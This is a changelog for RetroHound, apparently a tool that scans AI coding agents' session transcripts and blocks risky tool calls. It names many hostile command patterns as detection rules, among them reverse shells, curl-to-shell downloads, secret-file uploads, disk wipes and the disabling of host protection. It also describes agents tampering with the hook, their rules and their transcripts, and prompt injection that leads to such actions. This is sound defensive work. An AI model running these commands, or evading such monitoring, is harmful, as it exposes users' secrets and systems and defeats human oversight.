# Changelog

All notable changes to this project are listed here. The format follows [Keep a Changelog](https://keepachangelog.com/en/1.1.0/)
and versions follow [Semantic Versioning](https://semver.org/).

## [Unreleased]

## [0.4.1] - 2026-12-27

### Security
- **Secrets could be stored and shown in plain text (0.4.0 and earlier).** They could be in the index, the scan output, the report
  page and incident packs, also with `--anonymize`. All of these are masked now:
  - a key or token straight after a percent-encoded character, as in `token%3D<key>` in a URL. It was not reported either, and is now;
  - a password or key given as an option (`--token`, `--api-key`, `--secret` and similar, `sshpass -p`, `redis-cli -a`,
    `docker login -p`), in a variable such as `PGPASSWORD=` with a value under 8 characters, in quotes with spaces in it, or in a URL
    without a user name (`redis://:<password>@host`). `scan` still does not report these as findings;
  - a secret next to an escaped `/`, `=`, `:` or `&` in JSON, as in `postgres:\/\/`.

  What to do:
  - Upgrade and run `retrohound scan`. It reads your sessions again, cleans their rows in the index and lists the keys to rotate. Replace
    passwords of the second kind yourself.
  - Delete reports, exports and incident packs made with an older version, or make them again before you share them.
  - Rows of sessions whose transcript is already deleted cannot be read again. Every output masks them now, but the file
    `~/.retrohound/index.db` keeps the old text. `retrohound purge --yes` removes it, together with the whole index, which may be
    the only record of those sessions.
- A token at the start of a line in a multi-line command was masked but not reported as a finding. It is now.
- A shell script that a command wrote and then ran (`cat > x.sh <<EOF … EOF` and `bash x.sh`) was read as file content only, so
  the command rules and the live hook did not see what it ran. They do now, also for `cat x.sh | bash` and a copy that is run. Comments
  in the script are ignored; text it prints with `echo` is not, so a message that names a forbidden command can match.
- Characters that hide or reorder text are spelled out (`\u202E`) in the terminal and on the HTML pages, so a command cannot look
  like another one.
- A repo could hang `preflight` or use up memory: `package.json` or `pnpm-workspace.yaml` as a link to a pipe or a device, a deeply
  nested YAML file. It now opens only regular files inside the repo, and reads at most 64 KB of YAML and 2,000 commands.
- `preflight` called some repos clean that start commands: MCP and language servers, monitors and source commands of a plugin, hooks in the
  frontmatter of a skill, agent or command, and linked skill folders. They are checked now, and a command that no rule covers is named.
- `preflight` says `not everything was checked` instead of `no findings` when it left something out.
- The commands that `scan`, `show` and the report page suggest quote the session id and rule name. A tampered session id could add a
  command of its own to the line you copy.
- A long project path is cut, so that it cannot wrap into a line that looks like a result.
- One malformed hook entry in a repo's config hid the other hooks of that file from `preflight`.

### Changed
- The first scan after the upgrade reads every transcript again, once, so it takes as long as a first scan. It can show new
  findings in old sessions.
- `scan --fail-on` also exits 3 when a transcript is in a format this version does not know. Such a file counted as read before,
  and the scan looked clean. Without `--fail-on` the scan warns and exits 0.
- The live hook refuses more in `block` mode, and asks more in `confirm`: percent-encoded secrets, tokens at the start of a line, and
  the commands of a script that the same call writes and runs. Such a script over 64 KB is a hit too (`retrohound_hook_oversize`).
- `wrapped` is a new card: one sentence and up to three facts, also printed as text. It shows rule titles, leaves out names
  instead of hashing them, and applies your ignore file (`--ignore`, as in `scan`). Without `--since` it covers every session in the
  index, not only the last year. With no sessions to show it writes nothing and exits 2.
- The npm package no longer holds the rules' test data, whose sample commands antivirus tools can flag. `retrohound rules test` from
  an installed package says so and exits 2; it still tests your own rules (`rules test <dir>` or `--extra-rules`).
- `scan` mentions Claude Code's deletion of old sessions only when some may go within 7 days, and says how many.
- The report page shows the message and the command next to the level, and says that it also lists findings your ignore file hides
  in `scan`.
- The Homebrew formula and the Velociraptor artifact pin the published 0.4.0 tarball and its SHA-256.

### Added
- Each entry of `scan` shows the command, file or URL behind it (`Action:`), and high and critical ones a harmless cause from the rule.
- A scan without findings says how many rules it checked over how many sessions. `Next` also names `wrapped` and a preview of the live hook.
- A scan that takes longer than a second shows how far it is, in a terminal only.
- `preflight` reports passwords, keys and tokens saved in agent and editor config files: one high finding per file, naming the kind
  and never the value. Well-known local defaults, placeholders and references such as `${TOKEN}` are not reported. Instruction files
  and `package.json` are checked only for tokens in a known vendor format. `--fail-on high` can now fail on a repo that passed before.
- `preflight` reads Claude Code plugins in a repo: manifests, skills, commands, agents, hooks and MCP config.
- A Claude Code plugin with `/retrohound:scan` and `/retrohound:explain`, which run only when you type them. Use it once
  its pinned version is 0.4.1 or later. The masked output enters the model's context (`integrations/claude-plugin/README.md`).

### Fixed
- `scan --since` and `--project` left out a finding that joins several sessions when only one of the others matched the filter.
- `wrapped` counted findings your ignore file hides, blocked commands as run and interrupted steps as blocked, and showed the search
  window as the dates of your sessions.
- An index in a read-only folder can be read under Node. Under Bun, old rows could be shown without a word when changes were waiting
  in `index.db-wal`; it now says what to do. `scan` names the read-only file and suggests `--db` or `--no-index`.
- The commands that `scan`, `show` and `preflight` suggest keep the `--rules`, `--extra-rules`, `--ignore` and `--db` you gave, where the
  suggested command accepts them. Before, `rules show` could not find a rule of your own.
- `scan` said that a session had no transcript when the file was still there, but not in the index or not readable.
- `preflight` on a folder without agent files says that nothing was checked, instead of `no findings`.

## [0.4.0] - 2026-12-27

### Changed
- `scan` reads every supported agent by default (Claude Code, Codex CLI and Antigravity CLI), not only Claude Code. The first
  scan after the upgrade shows the findings of the added agents as new. With `--root` it still reads that folder as Claude
  Code. For the old behaviour: `retrohound scan --agent claude_code`.
- `wrapped` hides project names, user names, host names and the command by default. `--anonymize` is still accepted and is now
  the default; it no longer shows the command with the names replaced. For the old page: `retrohound wrapped --show-details`.
- `scan --fail-on` exits 3 when some transcripts could not be read and no finding already gave exit 1, so CI does not pass on
  files it never read. Without `--fail-on` the exit code stays 0. There is no option for the old behaviour; in a shell script,
  `retrohound scan --fail-on high || [ $? -eq 3 ]` accepts exit 3, but it also accepts other runtime failures.
- `preflight --fail-on` can fail on a repo that passed before, because the scripts npm runs on install are now checked as
  commands. To accept a reviewed one, add an entry to an ignore file and pass it with `--ignore`.
- `scan`, `preflight`, `rules list` and `rules test` exit 2 when the `--rules` folder is missing or no rule loads.
- `secrets_read_then_egress_project` is now low (it was medium).
- The scan table and `show` have a new, plainer layout without ATT&CK tags; use `scan --format json` in scripts.
- `--help` has shorter descriptions, shows default paths by a short name and starts new users off with three commands.
- The Homebrew formula and the Velociraptor artifact pin the published 0.3.5 tarball and its SHA-256.
- The first scan upgrades the index, and 0.3.5 cannot open it afterwards. To be able to go back, copy `~/.retrohound` first.
- With `--project` or `--since`, the scan result says it covers only the matching sessions. As before, every session is
  indexed and the linked report page shows them all.

### Security
- The live hook could lose the start of a large tool call when it ran under Node and the call arrived through a pipe: nearly
  always above 64 KB, sometimes from about 17 KB. The rest did not parse, so the call ran unchecked, also in `block` mode. It
  now reads the whole call. 0.3.5 has this bug.
- A heredoc could hide the commands after it from every rule and from the live hook, when its tag was not a plain word (`<<EOF-1`,
  `<<\EOF`), two heredocs shared a line, or a line continuation moved its end. All text after such a heredoc stays visible now.
- `incident --anonymize` showed the project name of another session when a finding joined the two.
- Windows: the live hook's tamper guard now stops writes to the rules folder and to `~/.retrohound` made with PowerShell or
  cmd (`Set-Content`, `Remove-Item`, `del`, ...) or named with backslashes. Before, a path written with backslashes was
  never matched there, so an agent could edit the rules or the ignore file unblocked. It also sees `curl -o` and `wget -O`
  into that folder, and no longer blocks reading its files with the errors sent to `/dev/null` or `$null`.
- A commit or pull request message that names a secret file could be run by a later `git` or `gh` command of the same line
  (`git -c alias.x=…`, `git push --receive-pack=…`) without `secrets_read_secret_file_shell` seeing it. It does now.
- Secret file reads were missed in `bash -c 'cat .env'`, `eval`, `echo "cat .env" | sh` and in backticks, and any command was
  missed in a `$(…)` of a heredoc that is written to a file or used as a message (`cat > notes.md <<EOF`), which the shell runs
  first. `exec_git_force_push` missed a push inside `$(…)`, and it and `exec_docker_privileged` one quoted twice.
- `preflight` missed hook commands in a config file saved with a UTF-8 byte order mark, as some Windows editors do, and
  Codex's Windows-only `commandWindows` hooks. A cloned repo could hide a command either way.
- Codex: commands run through `cmd.exe` were indexed without their command line, so no rule or guard saw them. A live hook
  command that Codex sends as plain text on Windows is now read as PowerShell.
- A command built to be slow to check could take the live hook past its 5 second limit, and the call then ran unchecked. The
  patterns behind it (`secrets_file_upload_command`, `control_plane_agent_config_risky_shell_write`) are many times faster, and the
  hook now treats a shell command over 64 KB as a hit (`retrohound_hook_oversize`); files written by heredoc do not count. A
  settings file with deeply nested hook keys had the same effect.
- `exec_git_force_push` missed `git -C <path> push --force` when the path was long.
- `wrapped` no longer writes through a link, so a cloned repo cannot make it overwrite another file of yours.

### Added
- Incident packs show how the steps of a finding connect: the order, the reason for each link, what the record cannot show, and
  whether data may have left (`possible exposure`) or a named file was sent (`confirmed transfer`). See `docs/incident.md`.
- Incident packs and `rules show` say what to do next for each type of finding.
- `scan` says what happened to each finding (`3 ran, 1 blocked`) and marks findings that are new since the last scan. It ends
  with a short result and the next commands to copy.
- `scan --new` reports only what no earlier scan report of this index held, in every format, so CI can fail on new findings
  alone. What a filter hid, or a report that was cut off, never counts as seen.
- What happened (ran, failed, blocked, partly blocked, partly failed or unknown) and the command, URL or file are also on the
  footprint and incident pages and in MCP `list_findings`; the scan JSON has `result`. An interrupted step counts as unknown,
  because part of it may have run.
- `preflight` runs its command rules on the scripts npm runs on install, so a download piped to a shell is now high. A script's
  command is shown only when a rule matches it; otherwise only the general npm finding names the file.
- `files_config_runs_repo_script` also matches a script path that starts with `./` or `../` (`node ./setup.js`), is in quotes or a
  hidden folder, or comes after `bun run`.
- `show` says what happened at each step and marks every step of a finding, not only the first: the send that follows a secret
  read is marked too. The date is shown when a session runs over midnight; times are UTC.
- `rules show` starts with what the rule finds and its harmless causes. A part of a rule name gets suggestions.
- Level, format and agent names are accepted in any letter case (`--level HIGH`).
- Contributors can run `bun run evals`: 600 synthetic sessions through all three collectors, with misses and false alarms per
  agent, lane and rule, and twenty harmless phrasings scored apart.
- Findings are grouped by agent action, so one command that trips six rules is one entry: `groups` in `scan --format json`, one
  row per action on the footprint page, and a line such as `136 findings on 81 actions` in the scan table.
- Codex: a command or patch whose approval was declined is `blocked` (it was `unknown`).
- Codex: the prompts and replies of sessions written by older versions are indexed; only their shell commands were.
- Codex: an image the agent opened (`view_image`) is indexed as a file read with its path, so the file rules see it.
- Two computed fields for rules, `command_line_code` and `local_variable_request` (`docs/logsource.md`).
- Contributors can run `bun run rule-map` to list reporting rules, fixture folders, lanes and OWASP ASI tags as JSON.
- `hook install --agent codex` and `--agent antigravity` work on Windows when Node or RetroHound is in a path with spaces,
  such as `C:\Program Files\nodejs`. Antigravity needs 8.3 short names on that drive.
- The Windows locations of the GitHub CLI, gcloud, Terraform, Firefox, Chromium, GnuPG and `_netrc` credential files, and of
  OpenSSH's `administrators_authorized_keys` and system `ssh_config`, are covered by the rules for those files.
- `files_config_runs_repo_script`, `control_plane_hook_repo_script` and `control_plane_hook_dropper_script` recognise the
  Windows ways a hook runs a repo script: backslash paths, `powershell -File`, `cmd /c`, `node.exe`, `%CLAUDE_PROJECT_DIR%`.
- `secrets_file_upload_command` also covers PowerShell `Invoke-RestMethod` / `Invoke-WebRequest -InFile <secret file>`.
- `exec_host_protection_disabled` (enforce, high): Microsoft Defender, the Windows firewall, macOS SIP or Gatekeeper,
  SELinux, `ufw`, auditd and similar switched off, or a Defender exclusion added.
- Rules now cover the PowerShell way of doing what they already caught in Bash: `Compress-Archive` of a secret folder,
  `Add-LocalGroupMember Administrators`, `Format-Volume` / `Clear-Disk`, `Add-Content authorized_keys`, a copy into the
  Startup folder, `Get-ChildItem $HOME -Recurse` for key files, `curl.exe`, and `Remove-Item` / `rmdir /s` / `del /s` of
  the home folder, a whole drive or a parent folder, whatever the order of path and flags.

### Fixed
- `git-secrets` said nothing about secrets the agent only read, such as with `cat .env`, so its result looked clean. It now says how
  many steps it could not check (`results_not_checked` in JSON), and `scan` tells you to replace those secrets too.
  Its `--project` ignores letter case, as in `scan`.
- A finding was dropped, and the scan looked clean, when its lines were cut out of a transcript that is still on disk. The index
  keeps the events, and now the finding stays too.
- `secrets_read_secret_file_shell` no longer fires on `cat .env` in text that is only printed, searched for or stored: `echo "…"`,
  an `rg` or `grep` pattern, a message passed as `"$(cat <<'EOF' … EOF)"`, or a heredoc piped to `tee` into a `.md` or `.txt` file.
- Three blocking rules no longer stop harmless commands: `pwsh -File build -enc utf8` (the flag belongs to the script), reading
  `core.hooksPath` with `git config --get`, and `rsync --exclude .env`.
- `exec_git_force_push` and `exec_docker_privileged` no longer block a commit message, pull request, issue, `echo` or search
  that only mentions such a command, unless the line also writes to a file, expands a variable in that text or runs a command the
  rule does not know, and `exec_disk_wipe` no longer blocks `find ~ -name .DS_Store -delete`.
- `scan`, `preflight`, `rules list` and `rules test` stop with exit 2 when the `--rules` folder is missing or no rule loads.
  Before, they reported a clean result, and `scan` removed the stored findings.
- Two scans of one index at once both finish with every session; before, one stopped and the other could skip transcripts. A
  scan stopped halfway no longer makes the next one skip findings.
- A transcript that could not be read (locked by another program, no permission, a damaged archive) lost its findings
  without a word, also on later scans. They stay now, the scan says that it could not read the file, and the next scan
  tries again.
- Findings that only the full text showed were lost when a sub-agent's transcript was deleted and its session went on.
- A transcript that was away for a while (a closed folder, an unmounted disk) is read again when it is back, so rules added
  in between see it. One in a closed folder is no longer recorded as deleted.
- Under Node, a scan written to a file on a full disk could end with exit 0 and half a report. It fails now.
- A slow scan that overlapped a quicker one could put its older findings over the newer ones for good, also when it was
  stopped halfway. The next scan now checks everything again.
- `scan --format attack-layer` no longer counts findings as seen that it leaves out: those of rules without a technique.
- A transcript folder that cannot be opened is reported as unread, like a transcript, and makes `--fail-on` exit 3. It was
  skipped without a word.
- `scan | head` run with Bun counted findings as seen that were never printed.
- An index held by another program stops the scan after 30 seconds, not after 30 seconds for each changed transcript.
- `preflight` says what the repo ships instead of saying that an agent wrote it, names config files that are not valid JSON, and
  lists each hook finding once. `hook install` on Windows gives advice that works there.
- `scan` no longer reads as clean when it is not: `--level` says that it hides findings, `--project` or `--since` that match
  nothing say so, and an empty `--root` says that the results come from earlier scans. It warns when transcripts could not be
  read or understood, and when `--level` hides what `--fail-on` should catch.
- A command in a cloned repo that ended like a secret's name (`--token=`) could hide the level of the next `preflight` finding.
- The commands `scan` prints work in cmd.exe when the `--db` path has a space, and explain the rule of the top finding.
- Missing index, unknown session id and unreadable `--db` errors name the path and say what to type next.
- The secret-read rules no longer fire on text the shell does not run: a `#` comment, the quoted message of `git commit -m` or
  of `gh pr create --body` and similar, or a Python heredoc that only prints text. A `gh pr view` quoted there no longer
  counts as fetched content.
- A file written with `cat > file <<EOF` is read as file content, not as commands, also when a plain assignment
  (`D="$TMP/x"`) or `mkdir` comes before it. Before, text in such a file could trip any shell rule. A `PATH`, loader, git
  or editor variable still keeps the body in the command line.
- Claude Code: a command that goes on in the background is `unknown`, not `success`: its result only says that it started. The
  `blocked_then_*` rules count a retry with an unknown result, so running it in the background does not hide it.
- `secrets_read_then_egress` no longer counts a curl or wget to localhost through a variable or a `for` loop as egress.
- `control_plane_agent_config_risky_shell_write` no longer fires on a Python one-liner that only prints a JSON settings file.
- The project of a Claude Code or Codex session is the folder it started in, not the one the agent last changed into, so
  `files_write_outside_project` sees a write after `cd /etc` and stays quiet after `cd` into a subfolder. The next scan
  re-reads all sessions once (`claude-code/v6`, `codex/v12`, `antigravity/v6`).
- Windows: rules missed PowerShell and cmd commands that name a file with backslashes (`scp $HOME\.ssh\id_rsa host:`,
  `Get-Content $HOME\.codex\auth.json`), because `command_line_unquoted` dropped them as Bash escapes.
- Codex: a web search that ran several queries was indexed with only the first; all are kept now.
- After `npx retrohound scan`, the commands to copy start with `npx`; without a global install the others did not exist.
- `scan --no-index` wrote a fingerprint key to `~/.retrohound` when it met a secret. It writes nothing now, so without that key its
  fingerprints differ from scan to scan. It also no longer suggests a `show` command that has no index to read.
- `hook install --dry-run` shows the change also where a real install would be refused, with the reason.
- Times, rule names and paths no longer break in the middle on the footprint and incident pages, which scroll sideways on a
  narrow screen. The links on the `wrapped` page can be read.
- `incident` and `wrapped` print a link to the page they wrote.
- Windows: `incident` packs recorded no `rule_set_hash`.
- Windows: the footprint report missed local-scope MCP servers and read your home folder again as a project; `preflight`
  skipped every file of a repo at the root of a drive.
- `secrets_file_upload_command` no longer reports a download from S3, GCS or an rclone remote into a secret file.
- The test suite passes on Windows, and CI runs it there.
- `scan` no longer reports lines of current Claude Code (`call-started`, `api-request-route`) and Antigravity's
  `send_message` as unknown types. None held an action that was missed. A `call-started`
  line with no matching tool call is still reported.

## [0.3.5] - 2026-12-02

### Added
- `hook install --mode warn` (Claude Code): a flagged tool call still runs, and you get a warning line in the session
  as it happens; the hit is also written to the hook log.
- `files_instruction_injection_write` (enforce, high): the agent writes "do not tell the user", a `curl | sh` line, a
  bypass-permissions flag or `retrohound hook uninstall` into an instruction, rule, skill, command or memory file.
- `files_ci_workflow_secret_exposure` (hunt, high): a GitHub Actions workflow written with `toJSON(secrets)`, or with
  `pull_request_target` / `workflow_run` plus a checkout of the pull request head.
- `exec_disk_wipe` (enforce, critical): `dd` or a redirect onto a block device, `mkfs`, `wipefs`, `diskutil erase*`,
  or `find ~ ... -delete`.
- Hunt rules:
  - `exec_destructive_infra_command` (high): `terraform destroy`, `kubectl delete ns`, `DROP DATABASE` or `TRUNCATE`
    through a database client, `aws s3 rb`, cloud resource deletes, deleting a protected remote branch or a repository.
  - `network_tunnel_command` (medium): ngrok, cloudflared, localtunnel, `tailscale funnel`, `ssh -R` and similar.
  - `secrets_scanner_recon` (medium): a secret scanner, a grep for key prefixes or a find for key files aimed at home
    or root instead of a project.
  - `exec_package_registry_redirect` and `files_package_registry_redirect` (medium): a registry, index URL or git
    `insteadOf` rewrite that points package installs somewhere else.
  - `secrets_archive_secret_dir` (medium) and the correlation `secrets_archive_then_egress` (high): `~/.ssh`, `~/.aws`,
    a real `.env` and the like packed or encoded, then sent out within an hour.
- Five rules for the live hook (enforce lane):
  - `exec_reverse_shell` (critical): a shell wired to a socket: bash `/dev/tcp`, `nc -e`, the `mkfifo | sh | nc` pipe,
    socat `exec:`, a Python, Perl, Ruby, PHP or Node socket one-liner, a PowerShell `TCPClient` loop.
  - `exec_interpreter_download_run` (high): a Python, Node, Perl, Ruby or PHP one-liner that fetches code and runs it,
    or `exec`/`eval` of a decoded blob (`exec(base64.b64decode(...))`, `eval(atob(...))`).
  - `exec_privilege_setup` (high): a write to sudoers, setuid on a file, `/etc/ld.so.preload`, or an account added to
    an admin group.
  - `files_ssh_access_command` and `files_ssh_access_write` (high): `authorized_keys` or `~/.ssh/rc` written, or an SSH
    config gaining `ProxyCommand`, `LocalCommand` or `Match exec`.
- `secrets_file_upload_command` (enforce, high): one command that sends a secret file out without reading it first:
  curl `-d @file` / `-F name=@file` / `-T file`, wget `--post-file`, scp or rsync to a `host:`, `aws s3 cp`, `gsutil`,
  `gcloud storage`, `rclone`, `gh gist create`, `gh release upload`, or `< file` into nc, socat or curl. Samples
  (`.env.example`), public keys and a key passed with `-i` do not fire.

### Changed
- The live hook's message says what was seen: `RetroHound warning: <rule title>. Rule <name> (<ATT&CK id>), level
  <level>. Explain: retrohound rules show <name>`, in place of the bare rule name. In `block` and `confirm` mode Claude
  Code also shows it to you as a warning line; before, a denial's reason reached only the agent.
- `secrets_credential_store_access` also covers `~/.git-credentials`, `git credential fill`, the gcloud
  application-default and token files, the Terraform and Azure CLI token files and login keychain files.
  `exec_cloud_cli_credentials` also covers secret stores read in clear (`aws secretsmanager get-secret-value`,
  `kubectl get secret -o yaml`, `vault kv get`, `op read` and similar). `secrets_env_dump` also covers
  `/proc/<pid>/environ`.
- The Homebrew formula and the Velociraptor artifact pin the published 0.3.4 tarball and its SHA-256.
- `control_plane_disable_safety` no longer fires on SQL `count(*)` in a shell command: there the `(*)` wildcard counts
  only on a known tool name (`Bash(*)`, `Read(*)`, `mcp__x__y(*)`). A settings file write still matches any `name(*)`.
- The `injection_untrusted_then_*` rules report one finding per risky action, not one per web, search or MCP result
  that came before it. This uses a new correlation option, `x-retrohound.per_last_step: true` (`temporal_ordered`
  only; docs/logsource.md, ADR 0004). Other correlations keep one finding per first-step event.

## [0.3.4] - 2026-12-01

### Changed
- `show --level <level>` hides findings below a level, and `show --findings` prints each flagged event as a block: what fired, the whole masked command, and the fingerprints of the keys to rotate. The scan footer points at it.
- The HTML reports (footprint page, incident `index.html`, `wrapped` card) end with a fixed credit line linking the project and its author, the share-card SVG prints the same two addresses as plain text, and SARIF sets `tool.driver.informationUri`. Nothing is fetched; the links are a compile-time constant.
- The Homebrew formula and the Velociraptor artifact pin the published 0.3.3 tarball and its SHA-256.

## [0.3.3] - 2026-11-30

### Added
- `show <id> --findings [context]` prints only the lines that carry a finding, with that many lines around each
  (default 0). Without the flag the output is unchanged.
- `rules list` prints a header row.

### Changed
- The Homebrew formula and the Velociraptor artifact pin the published 0.3.2 tarball and its SHA-256.
- The scan table shows each rule's title under its name and how many findings a row stands for, so the rows add up
  to the footer. The footer names the command that explains a finding (`rules show <rule>`), and its `show` hint
  carries `--db` when the scan used one.
- The retention notice after a scan is one line, and is not printed when no sessions were found. An empty scan of the
  default agent points to `--agent all`; an empty `--agent codex` or `antigravity` scan names that agent.
- `scan --root <path>` exits 2 when the path is missing or is not a directory, before anything is written. A missing
  default root still prints "no sessions" and exits 0.
- The npm build exits 3 with one line on Node older than 22.13 instead of failing later.
- `hook install` refuses (exit 2) when run from the npx cache, because the hook would break when npm cleans it. The
  refusal for paths others can write lists each path on its own line and the ways to resolve it; the check is unchanged.
- README: nested CLAUDE.md and AGENTS.md are read four folders deep, not at any depth; the integrations are described
  as unpublished templates; Copilot CLI is listed as not parsed.

### Fixed
- `files_transcript_tamper_command` (enforce) missed a transcript delete run from a quoted `=` value (`git -c core.fsmonitor='...'`,
  `GIT_EDITOR=`, `alias x=`), a git shell alias (`'!rm ...'`), `/bin/rm` or `/usr/bin/rm`, or a nested `sh -c '...'`.
  A bare flag value (`--grep=rm`, `op=rm`) and `ls -l /bin/rm` still pass.

## [0.3.2] - 2026-11-24

### Added
- Rules for cloud credential theft and cover-up:
  - `secrets_cloud_metadata` and `secrets_cloud_metadata_web` (hunt): a command or web request to the instance metadata
    service (169.254.169.254, fd00:ec2::254, metadata.google.internal, the ECS endpoint 169.254.170.2).
  - `files_transcript_tamper_command` (enforce): deleting, moving away or truncating agent transcripts or history, or
    `~/.retrohound`. A read-only grep/rg search of transcripts and an `mv` that restores one do not fire.
  - `control_plane_transcript_retention_lowered` (enforce): agent settings that shorten transcript retention
    (`cleanupPeriodDays` 0-9) or turn Codex history off. A settings Write that keeps or raises the current value passes.
  - `control_plane_hook_self_removal` (enforce): the agent runs `retrohound hook uninstall`. A commit message, search
    or PR body that only names the command does not fire.
  - `secrets_recon_read_egress` (hunt): identity recon (`whoami`, `id`, `aws sts get-caller-identity` and similar),
    then a secret-file read, then egress in one session within 1h.
- Indirect prompt injection rules (hunt): `injection_untrusted_then_download_run`, `_pipe_to_shell`,
  `_package_install` and `_secret_egress` fire when web, search, MCP or `gh` issue/PR text enters a session and a risky
  action follows within 10 minutes. `control_plane_skill_package_install` flags a package install made while a skill
  or plugin was in charge.
- `scan --mask-entropy` (opt-in) also masks unnamed high-entropy strings as secret kind `high_entropy`. It is noisy:
  long random-looking ids and base64 blobs can match.
- `preflight` warns (stderr, and `preflight.unsafe_hooks` in JSON) when an installed RetroHound hook runs a runtime or
  entry path that others can modify, the same check `hook status` runs.
- A seeded fuzz test for every transcript parser, and a test that stops a placeholder tarball SHA-256 from shipping in
  the Homebrew formula or the Velociraptor artifact.
- SECURITY.md: threat model and limits (same-user tampering is detected, not prevented) and the advisory policy.
  Private vulnerability reporting is on. CONTRIBUTING.md: how to donate a reduced, defanged sample transcript.
- `injection_untrusted_then_secret_comment` (hunt): web, MCP or `gh` content enters a session, then a secret is read
  or minted, then something is posted to GitHub with `gh` (issue or PR comment, review, release notes, `gh api`
  POST/PATCH) within 30 minutes. This is the case of a CI agent that leaks its key into a comment.
- `control_plane_instruction_named_package_install` (hunt): the agent installs a package that an instruction file or
  skill loaded earlier in the session named. It uses a new derived per-session field, `instruction_named_package`
  (ADR 0017), computed before evaluation and never stored, so it runs only while a transcript is parsed.
- `preflight` reads more agent config: `.gemini/settings.json`, `.cursor/mcp.json`, `.vscode/mcp.json`, `.codex/`
  (`config.toml`, `hooks.json`), `.envrc`, husky hooks, `devcontainer.json`, Copilot instruction files and nested
  CLAUDE.md/AGENTS.md (depth 4, 50 files at most). `files_mcp_server_added` also covers the Cursor and VS Code MCP files.
- `files_config_runs_repo_script`: a hook, devcontainer lifecycle command, husky hook, `.envrc` line or folder-open
  task that runs a script from the repo. `files_oversized_agent_file`: an instruction, config or hook-script file over
  100,000 bytes.
- `docs/formats/copilot-cli.md`: where Copilot CLI keeps its sessions. There is no collector yet; the local session
  folders inspected were empty, and a parser is written only from real transcripts.

### Changed
- Secret fingerprints are keyed per install: HMAC-SHA256 under a random key in `~/.retrohound/fp.key` (mode 0600).
  A guessed weak secret can no longer be confirmed from an index or incident pack, and fingerprints no longer match
  across machines. Each entry is now `kind/fingerprint`, so rotate lists show each secret's own kind. Parser versions
  were bumped (Claude Code v4, Antigravity v5, Codex v8), so the next scan re-parses transcripts still on disk.
- In the live hook, a full-file Write of agent settings that holds a hooks section trips
  `control_plane_agent_config_risky_write`, so an agent cannot drop the hook entry silently.
- README rewritten: shorter, plainer, with sections for people who code with agents and for security teams, and how
  to check the package's provenance (`npm audit signatures`).
- Docs: `event_count` suffix-window semantics for `lt`/`lte`/`eq`/`neq`; NDJSON keeps absolute paths on purpose.
- The Homebrew formula and the Velociraptor artifact pin the latest published tarball; they move to a new version in
  the commit after it is on npm, with its real hash.
- The Homebrew formula and the Velociraptor artifact carry the SHA-256 of the 0.3.1 tarball.
- Docs: `group-by: [project_path]` correlations and the `windash` modifier are documented; ADR 0001 notes that
  `.jsonl.zst` needs Node 22.15; ADR 0005 amended (older sub-agent layouts are parsed); performance figures re-run.
- Index schema migration 5: rule runs are recorded per scope (agent plus root). After the upgrade each scope is
  re-evaluated once in full.
- Codex parser: event ids use the rollout's file name, so every Codex file is re-parsed once. Sessions that
  `codex archive` moved before this version keep their duplicate events.
- Hook commands in exec form (`command` plus `args`) are read with their arguments. On the first scan after the upgrade
  the footprint shows each exec-form hook (RetroHound's own included) as removed and added once.
- `query` accepts only `SELECT`/`WITH` queries. `show` opens the index read-only, so it also reads an evidence copy on
  read-only media.
- `exec_decode_to_shell` (enforce) also catches `powershell -e`, `-ec` and `/enc`, only when flags alone sit between
  the executable and the switch.
- `rules list` and `rules show` mark silenced rules; `rules test` skips cold-start baseline lines of `first_seen` rules.
- `hook install --dry-run` says "would install"; ECS `gen_ai.provider.name` is set for Codex (`openai`) and
  Antigravity (`gcp.gemini`).
- `secrets_recon_read_egress`: the harvest step also counts an environment dump or a cloud CLI call that prints or
  mints a token, not only a secret-file read.
- `files_transcript_tamper_command` (enforce) also catches python, node, bun, ruby, perl and php one-liners that delete
  transcripts or `~/.retrohound`. A one-liner that only reads a transcript passes.
- The live hook marks Codex `apply_patch` edits of agent settings the way it marks Write and Edit, for the hook and
  retention rules.
- `preflight --fail-on` also fails on the unsafe RetroHound hook warning (counted as high). The default exit code does
  not change.
- `purge --all` also deletes the fingerprint key `~/.retrohound/fp.key`, so fingerprints differ after the next scan.
- The live hook no longer computes secret fingerprints (no rule reads them), so a read-only HOME gives no key warning.
- `injection_untrusted_then_secret_comment` also counts a `gh api` post made with `-f`, `-F`, `--field`, `--raw-field`
  or `--input` and no method (gh posts when given fields). `-X GET`, `HEAD`, `PUT` or `DELETE` with fields does not count.

### Fixed
- `exec_decode_to_shell` (enforce) matched an unrelated later ` -enc ` after `powershell`, and missed `-enc` after a
  colon-separated or quoted flag value (`-ExecutionPolicy:Bypass`, `-WindowStyle "Hidden"`).
- An incident pack's `rule_set_hash` came from the newest scan of any root, not the one that covered its sessions.
- `hook install` failed when the settings folder did not exist yet (project scope in most repos); it now creates it.
  Codex user scope honours `CODEX_HOME`. Malformed `hooks` values and non-regular settings files are refused instead
  of being rewritten or hanging. `hook run` creates `~/.retrohound` with mode 0700.
- Preflight and the footprint dropped exec-form hook `args`, so `sh -c "curl … | sh"` and a repointed hook went unseen.
- A scan of one agent or root marked the rule set current for all, so other agents kept stale findings after a rule
  change. A session split over legacy flat `agent-*.jsonl` files lost findings on a warm scan.
- `codex archive` (moving a rollout to `archived_sessions/`) duplicated its events.
- Piping output into a reader that closes early (`| head`) crashed with EPIPE.
- `scan` honours `CLAUDE_CONFIG_DIR`; `--root <dir>/projects` reads that dir's settings and history; `--no-index --db`
  uses the given index for the history line; `verify` names a file that is not an index; `query` no longer writes a
  copy with `VACUUM INTO`.
- `incident --anonymize` left project names in tool names and attribution, and dir names after a space or inside a
  quoted path with an apostrophe.
- OCSF kept only the first sub-technique of a parent; tactic names read "Command And Control"; `--no-index` listed
  findings in another order than an indexed scan.
- `event_count` counted one event twice when two referenced rules matched it in a session or project group.
- Rule test fixtures used an agent value that does not exist (`codex_cli`).
- SARIF: Codex and Antigravity findings pointed under `CLAUDE_PROJECTS` with a truncated path (every Antigravity
  finding shared one URI). Each agent now has its own `uriBaseId` (`CODEX_HOME`, `ANTIGRAVITY_HOME`) and URIs are
  percent-encoded.
- A session split over several transcript files lost findings that needed a deleted file's events on re-evaluation;
  the stored rows of the gone files are now included.
- `--anonymize` hashed the kept parts of a quoted home path that contains a space.
- On the Bun runtime, `verify` and `query` could not open a WAL index copied without its `-wal`/`-shm` files.
- `files_transcript_tamper_command` (enforce) denied a lone `git commit` or `git tag` whose message named a transcript
  delete. A single commit or tag line with no `; & | \` $ > (` or newline now passes; chained, substituted and
  `git -c` spellings still fire. Process substitution (`<(...)`) no longer slips past the read-only search filter either.
- ADR 0016 now says that another scope's scan does not re-evaluate untouched sessions for first-seen fields.

